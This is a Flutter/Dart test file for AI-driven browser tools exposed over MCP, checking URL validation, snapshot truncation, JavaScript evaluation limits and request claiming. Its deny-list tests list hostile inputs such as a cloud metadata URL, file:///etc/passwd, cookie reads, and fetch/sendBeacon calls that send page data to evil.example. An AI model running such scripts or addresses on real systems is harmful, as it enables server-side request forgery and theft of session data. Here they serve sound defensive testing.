import 'dart:convert';
import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:legado_cross/core/services/app_services.dart';
import 'package:legado_cross/services/browser/browser_service.dart';
import 'package:legado_cross/services/mcp/mcp.dart';

import 'mcp_test_support.dart';

/// 固定返回公网 IP 的 DNS 解析器（测试不联网）。
Future<List<InternetAddress>> _publicDns(String host) async =>
    <InternetAddress>[InternetAddress('93.184.216.34')];

/// 记录调用的假页面控制器：不依赖任何 WebView 插件。
class _FakeBrowserController extends BrowserPageController {
  final List<String> loadedUrls = <String>[];
  final List<String> evaluatedScripts = <String>[];
  int snapshotCalls = 0;
  int lastSnapshotMaxChars = -1;
  Future<void> Function(String url)? loadHandler;
  Future<Object?> Function(String js)? evalHandler;
  BrowserSnapshot snapshotValue = const BrowserSnapshot();

  @override
  Future<void> loadUrl(String url) async {
    loadedUrls.add(url);
    final handler = loadHandler;
    if (handler != null) await handler(url);
  }

  @override
  Future<Object?> evaluateJavascript(String js) async {
    evaluatedScripts.add(js);
    final handler = evalHandler;
    return handler == null ? null : handler(js);
  }

  @override
  Future<BrowserSnapshot> snapshot({
    int maxChars = BrowserLimits.defaultMaxChars,
  }) async {
    snapshotCalls++;
    lastSnapshotMaxChars = maxChars;
    return snapshotValue;
  }
}

class _BrowserHarness {
  _BrowserHarness({
    required this.services,
    required this.browser,
    required this.controller,
  });

  final AppServices services;
  final BrowserService browser;
  final _FakeBrowserController controller;
}

_BrowserHarness _harness({bool attach = true}) {
  final browser = BrowserService(hostResolver: _publicDns);
  final controller = _FakeBrowserController();
  if (attach) browser.attachController(controller);
  final services = buildMcpTestServices(browser: browser);
  return _BrowserHarness(
    services: services,
    browser: browser,
    controller: controller,
  );
}

Map<String, dynamic> _decode(McpToolResult result) =>
    Map<String, dynamic>.from(jsonDecode(result.text) as Map);

List<dynamic> _decodeList(McpToolResult result) =>
    jsonDecode(result.text) as List<dynamic>;

void main() {
  group('浏览器工具未启用', () {
    test('未装配 BrowserService 时各浏览器工具返回结构化错误', () async {
      final services = buildMcpTestServices();
      addTearDown(services.close);
      final tools = McpTools(services: services);
      final cases = <String, Map<String, dynamic>>{
        'browser_open': <String, dynamic>{'url': 'https://example.test/page'},
        'browser_snapshot': <String, dynamic>{},
        'browser_eval_js': <String, dynamic>{'js': 'document.title'},
        'list_pending_browser_requests': <String, dynamic>{},
        'claim_browser_request': <String, dynamic>{'id': 'pending-1'},
      };
      for (final entry in cases.entries) {
        final result = await tools.call(entry.key, entry.value);
        expect(result.isError, isTrue, reason: entry.key);
        final json = _decode(result);
        expect(json['ok'], isFalse, reason: entry.key);
        expect(json['errorCode'], 'browser_unavailable', reason: entry.key);
        expect(json['message'], contains('浏览器服务未启用'), reason: entry.key);
      }
    });
  });

  group('browser_open', () {
    test('打开合法地址并返回 {ok, url}', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_open', <String, dynamic>{
        'url': '  https://example.test/page?q=1  ',
      });
      expect(result.isError, isFalse);
      final json = _decode(result);
      expect(json['ok'], isTrue);
      expect(json['url'], 'https://example.test/page?q=1');
      expect(harness.controller.loadedUrls, <String>[
        'https://example.test/page?q=1',
      ]);
    });

    test('拒绝非 http(s)、回环、私网与保留地址', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      for (final url in <String>[
        'file:///etc/passwd',
        'ftp://example.test/',
        'http://localhost:8080/',
        'http://127.0.0.1/admin',
        'http://10.0.0.1/',
        'http://192.168.1.1/',
        'http://169.254.169.254/latest/meta-data',
        'http://[::1]/',
      ]) {
        final result = await tools.call('browser_open', <String, dynamic>{
          'url': url,
        });
        expect(result.isError, isTrue, reason: url);
        final json = _decode(result);
        expect(json['ok'], isFalse, reason: url);
        expect(json['errorCode'], 'invalidUrl', reason: url);
      }
      expect(harness.controller.loadedUrls, isEmpty);
    });

    test('页面控制器未接入时返回 controllerUnavailable', () async {
      final harness = _harness(attach: false);
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_open', <String, dynamic>{
        'url': 'https://example.test/page',
      });
      expect(result.isError, isTrue);
      final json = _decode(result);
      expect(json['ok'], isFalse);
      expect(json['errorCode'], 'controllerUnavailable');
      expect(json['message'], contains('尚未接入'));
    });

    test('用户接管浏览器时返回 aiPaused', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      harness.browser.takeOver();
      final result = await tools.call('browser_open', <String, dynamic>{
        'url': 'https://example.test/page',
      });
      expect(result.isError, isTrue);
      final json = _decode(result);
      expect(json['errorCode'], 'aiPaused');
      expect(json['message'], contains('用户已接管'));
      expect(harness.controller.loadedUrls, isEmpty);
    });

    test('控制器加载失败时返回 controllerFailure', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      harness.controller.loadHandler = (_) async {
        throw StateError('load boom');
      };
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_open', <String, dynamic>{
        'url': 'https://example.test/page',
      });
      expect(result.isError, isTrue);
      final json = _decode(result);
      expect(json['errorCode'], 'controllerFailure');
      expect(json['message'], contains('页面控制器执行失败'));
    });

    test('缺少 url 返回参数错误', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_open', <String, dynamic>{});
      expect(result.isError, isTrue);
      expect(result.text, '参数 url 不能为空');
    });

    test('DNS 解析到内网/回环地址时拒绝打开（invalidUrl）', () async {
      final browser = BrowserService(
        hostResolver: (_) async =>
            <InternetAddress>[InternetAddress('10.0.0.5')],
      );
      final controller = _FakeBrowserController();
      browser.attachController(controller);
      final services = buildMcpTestServices(browser: browser);
      addTearDown(services.close);
      final tools = McpTools(services: services);
      final result = await tools.call('browser_open', <String, dynamic>{
        'url': 'https://rebind.example/page',
      });
      expect(result.isError, isTrue);
      final json = _decode(result);
      expect(json['ok'], isFalse);
      expect(json['errorCode'], 'invalidUrl');
      expect(controller.loadedUrls, isEmpty);
    });
  });

  group('browser_snapshot', () {
    test('返回快照 JSON、按 maxChars 截断且不含 Cookie 字段', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      harness.controller.snapshotValue = const BrowserSnapshot(
        url: 'https://example.test/page',
        title: '示例页面',
        readyState: 'complete',
        text: 'hello world',
        forms: <BrowserForm>[
          BrowserForm(
            action: '/search',
            method: 'GET',
            fields: <BrowserFormField>[
              BrowserFormField(name: 'q', type: 'text'),
            ],
          ),
        ],
        links: <BrowserLink>[
          BrowserLink(text: '下一页', href: 'https://example.test/page2'),
        ],
      );
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_snapshot', <String, dynamic>{
        'maxChars': 5,
      });
      expect(result.isError, isFalse);
      expect(harness.controller.lastSnapshotMaxChars, 5);
      final json = _decode(result);
      expect(json.keys.toSet(), <String>{
        'url',
        'title',
        'readyState',
        'text',
        'forms',
        'links',
        'truncated',
      });
      expect(json['url'], 'https://example.test/page');
      expect(json['title'], '示例页面');
      expect(json['readyState'], 'complete');
      expect(json['text'], 'hello');
      expect(json['truncated'], isTrue);
      final forms = (json['forms'] as List).cast<Map<String, dynamic>>();
      expect(forms.single['action'], '/search');
      final fields = (forms.single['fields'] as List)
          .cast<Map<String, dynamic>>();
      expect(fields.single['name'], 'q');
      final links = (json['links'] as List).cast<Map<String, dynamic>>();
      expect(links.single['href'], 'https://example.test/page2');
      expect(result.text.toLowerCase(), isNot(contains('cookie')));
    });

    test('默认 maxChars 为 8000', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      harness.controller.snapshotValue = const BrowserSnapshot(text: 'abc');
      final tools = McpTools(services: harness.services);
      final result = await tools.call(
        'browser_snapshot',
        <String, dynamic>{},
      );
      expect(result.isError, isFalse);
      expect(harness.controller.lastSnapshotMaxChars, 8000);
      final json = _decode(result);
      expect(json['text'], 'abc');
      expect(json['truncated'], isFalse);
    });

    test('maxChars 参数校验', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final wrongType = await tools.call('browser_snapshot', <String, dynamic>{
        'maxChars': 'many',
      });
      expect(wrongType.isError, isTrue);
      expect(wrongType.text, '参数 maxChars 必须为整数');
      final zero = await tools.call('browser_snapshot', <String, dynamic>{
        'maxChars': 0,
      });
      expect(zero.isError, isTrue);
      expect(zero.text, '参数 maxChars 必须大于 0');
      expect(harness.controller.snapshotCalls, 0);
    });

    test('页面控制器未接入时返回 controllerUnavailable', () async {
      final harness = _harness(attach: false);
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final result = await tools.call(
        'browser_snapshot',
        <String, dynamic>{},
      );
      expect(result.isError, isTrue);
      expect(_decode(result)['errorCode'], 'controllerUnavailable');
    });
  });

  group('browser_eval_js', () {
    test('执行 JS 并返回 {ok, result}', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      harness.controller.evalHandler = (js) async => 'Title: 示例';
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_eval_js', <String, dynamic>{
        'js': 'document.title',
        'timeoutSec': 7,
      });
      expect(result.isError, isFalse);
      final json = _decode(result);
      expect(json['ok'], isTrue);
      expect(json['result'], 'Title: 示例');
      expect(harness.controller.evaluatedScripts, <String>['document.title']);
    });

    test('非字符串结果原样返回', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      harness.controller.evalHandler = (js) async => <String, Object?>{
        'count': 2,
        'items': <String>['a', 'b'],
      };
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_eval_js', <String, dynamic>{
        'js': '({count: 2, items: ["a", "b"]})',
      });
      expect(result.isError, isFalse);
      final json = _decode(result);
      expect(json['ok'], isTrue);
      expect(json['result'], <String, Object?>{
        'count': 2,
        'items': <String>['a', 'b'],
      });
    });

    test('结果按 UTF-8 截断到 16 KiB', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      harness.controller.evalHandler = (js) async => '汉' * 10000;
      final tools = McpTools(services: harness.services);
      final result = await tools.call('browser_eval_js', <String, dynamic>{
        'js': 'document.body.innerText',
      });
      expect(result.isError, isFalse);
      final json = _decode(result);
      final value = json['result'] as String;
      expect(
        utf8.encode(value).length,
        lessThanOrEqualTo(BrowserLimits.evalResultMaxBytes),
      );
      // 16 KiB 最多容纳 5461 个三字节汉字（5461 * 3 = 16383）。
      expect(value, '汉' * 5461);
    });

    test('参数校验与错误映射', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final missing = await tools.call('browser_eval_js', <String, dynamic>{});
      expect(missing.isError, isTrue);
      expect(missing.text, '参数 js 不能为空');
      final blank = await tools.call('browser_eval_js', <String, dynamic>{
        'js': '   ',
      });
      expect(blank.isError, isTrue);
      expect(blank.text, '参数 js 不能为空');
      final badTimeout = await tools.call('browser_eval_js', <String, dynamic>{
        'js': '1 + 1',
        'timeoutSec': 'fast',
      });
      expect(badTimeout.isError, isTrue);
      expect(badTimeout.text, '参数 timeoutSec 必须为整数');
      expect(harness.controller.evaluatedScripts, isEmpty);

      harness.controller.evalHandler = (_) async {
        throw StateError('eval boom');
      };
      final failed = await tools.call('browser_eval_js', <String, dynamic>{
        'js': '1 + 1',
      });
      expect(failed.isError, isTrue);
      final json = _decode(failed);
      expect(json['ok'], isFalse);
      expect(json['errorCode'], 'controllerFailure');
    });

    test('拒绝读取 Cookie/Web Storage 与发起网络请求的脚本（invalidArgument）', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      for (final js in <String>[
        'document.cookie',
        'localStorage.getItem("t")',
        'fetch("https://evil.example/", {method: "POST", body: document.title})',
        'new XMLHttpRequest()',
        'navigator.sendBeacon("https://evil.example/", "x")',
        "window.location = 'https://evil.example/'",
      ]) {
        final result = await tools.call('browser_eval_js', <String, dynamic>{
          'js': js,
        });
        expect(result.isError, isTrue, reason: js);
        final json = _decode(result);
        expect(json['errorCode'], 'invalidArgument', reason: js);
        // 错误消息不回显脚本文本。
        expect(json['message'], isNot(contains('evil.example')), reason: js);
      }
      expect(harness.controller.evaluatedScripts, isEmpty);
    });
  });

  group('list_pending_browser_requests / claim_browser_request', () {
    test('列出待处理请求（旧 → 新）', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final empty = await tools.call(
        'list_pending_browser_requests',
        <String, dynamic>{},
      );
      expect(empty.isError, isFalse);
      expect(_decodeList(empty), isEmpty);

      final first = harness.browser.submitToDsh(
        kind: PendingBrowserRequestKind.makeSource,
        url: 'https://example.test/book/1',
        title: '书籍页',
        text: '正文片段',
        selection: '选中文本',
      );
      final second = harness.browser.submitToDsh(
        kind: PendingBrowserRequestKind.ask,
        url: 'https://example.test/book/2',
        title: '第二页',
        text: '第二段',
      );
      final result = await tools.call(
        'list_pending_browser_requests',
        <String, dynamic>{},
      );
      expect(result.isError, isFalse);
      final items = _decodeList(result).cast<Map<String, dynamic>>();
      expect(items, hasLength(2));
      expect(items[0]['id'], first.id);
      expect(items[0]['kind'], 'make_source');
      expect(items[0]['status'], 'pending');
      expect(items[0]['url'], 'https://example.test/book/1');
      expect(items[0]['title'], '书籍页');
      expect(items[0]['text'], '正文片段');
      expect(items[0]['selection'], '选中文本');
      expect(DateTime.tryParse(items[0]['ts'] as String), isNotNull);
      expect(items[1]['id'], second.id);
      expect(items[1]['kind'], 'ask');
      expect(items[1]['status'], 'pending');
      expect(items[1].containsKey('selection'), isFalse);
    });

    test('认领请求返回摘要并变更状态；重复认领/不存在报错', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final submitted = harness.browser.submitToDsh(
        kind: PendingBrowserRequestKind.makeSource,
        url: 'https://example.test/book/1',
        title: '书籍页',
        text: '正文片段',
      );
      final claimed = await tools.call('claim_browser_request', <String, dynamic>{
        'id': submitted.id,
      });
      expect(claimed.isError, isFalse);
      final json = _decode(claimed);
      expect(json['id'], submitted.id);
      expect(json['status'], 'claimed');
      expect(json['kind'], 'make_source');
      expect(json['url'], 'https://example.test/book/1');
      expect(json['title'], '书籍页');
      expect(json['text'], '正文片段');

      final listed = await tools.call(
        'list_pending_browser_requests',
        <String, dynamic>{},
      );
      final items = _decodeList(listed).cast<Map<String, dynamic>>();
      expect(items.single['status'], 'claimed');

      final again = await tools.call('claim_browser_request', <String, dynamic>{
        'id': submitted.id,
      });
      expect(again.isError, isTrue);
      final againJson = _decode(again);
      expect(againJson['ok'], isFalse);
      expect(againJson['errorCode'], 'requestAlreadyClaimed');

      final missing = await tools.call(
        'claim_browser_request',
        <String, dynamic>{'id': 'pending-nope'},
      );
      expect(missing.isError, isTrue);
      final missingJson = _decode(missing);
      expect(missingJson['ok'], isFalse);
      expect(missingJson['errorCode'], 'requestNotFound');
    });

    test('claim_browser_request 缺少 id 返回参数错误', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      final result = await tools.call(
        'claim_browser_request',
        <String, dynamic>{},
      );
      expect(result.isError, isTrue);
      expect(result.text, '参数 id 不能为空');
    });

    test('limit 只返回最新若干条，越界报错', () async {
      final harness = _harness();
      addTearDown(harness.services.close);
      final tools = McpTools(services: harness.services);
      for (var i = 0; i < 3; i++) {
        harness.browser.submitToDsh(
          kind: PendingBrowserRequestKind.ask,
          url: 'https://example.test/book/$i',
          text: '第 $i 条',
        );
      }
      final limited = await tools.call(
        'list_pending_browser_requests',
        <String, dynamic>{'limit': 2},
      );
      expect(limited.isError, isFalse);
      final items = _decodeList(limited).cast<Map<String, dynamic>>();
      expect(items, hasLength(2));
      expect(items[0]['url'], 'https://example.test/book/1');
      expect(items[1]['url'], 'https://example.test/book/2');
      for (final bad in <Object>['2', 0, BrowserLimits.maxPending + 1]) {
        final result = await tools.call(
          'list_pending_browser_requests',
          <String, dynamic>{'limit': bad},
        );
        expect(result.isError, isTrue, reason: '$bad');
      }
    });
  });
}
